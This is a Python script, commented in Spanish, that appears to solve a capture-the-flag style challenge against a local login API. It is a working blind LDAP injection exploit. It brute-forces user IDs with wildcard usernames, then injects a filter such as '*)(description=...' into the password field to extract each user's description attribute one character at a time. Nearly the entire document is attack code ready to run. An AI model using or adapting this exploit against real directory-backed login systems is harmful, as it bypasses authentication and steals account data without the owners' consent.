import string
import requests

TARGET  = "http://127.0.0.1:8000/login-api"
CHARSET = string.ascii_lowercase + string.digits + "_"
CHARSET_ATTR = string.ascii_lowercase + string.digits + "{}_!@# " + string.ascii_uppercase

# ── Fase 1: enumerar UIDs ─────────────────────────────────────────────────────
def brute_uids() -> list[str]:
    found_uids = []

    def recurse(prefix: str):
        resp = requests.get(TARGET, params={"username": f"{prefix}*", "password": "*"})
        if resp.json().get("status") != "ok":
            return

        extended = False
        for char in CHARSET:
            resp2 = requests.get(TARGET, params={
                "username": f"{prefix}{char}*",
                "password": "*"
            })
            if resp2.json().get("status") == "ok":
                recurse(prefix + char)
                extended = True

        if not extended:
            print(f"[+] UID: {prefix}")
            found_uids.append(prefix)

    for char in CHARSET:
        recurse(char)

    return found_uids


# ── Fase 2: extraer description de cada UID ───────────────────────────────────
def extract_attr(uid: str, attr: str = "description") -> str:
    found = ""
    while True:
        matched = False
        for char in CHARSET_ATTR:
            candidate = found + char
            payload   = f"*)({attr}={candidate}*"
            resp = requests.get(TARGET, params={"username": uid, "password": payload})

            if resp.json().get("status") == "ok":
                found = candidate
                print(f"  [+] {uid} → {attr}: {found}")
                matched = True
                break

        if not matched:
            return found


# ── Main ──────────────────────────────────────────────────────────────────────
print("[*] Fase 1 — Enumerando UIDs...\n")
uids = brute_uids()

print(f"\n[*] Fase 2 — Extrayendo description de {len(uids)} usuario(s)...\n")
results = {}
for uid in uids:
    print(f"[*] {uid}")
    results[uid] = extract_attr(uid)

print("\n=== RESULTADOS FINALES ===")
for uid, val in results.items():
    print(f"  {uid:15} → {val if val else '(sin descripción)'}")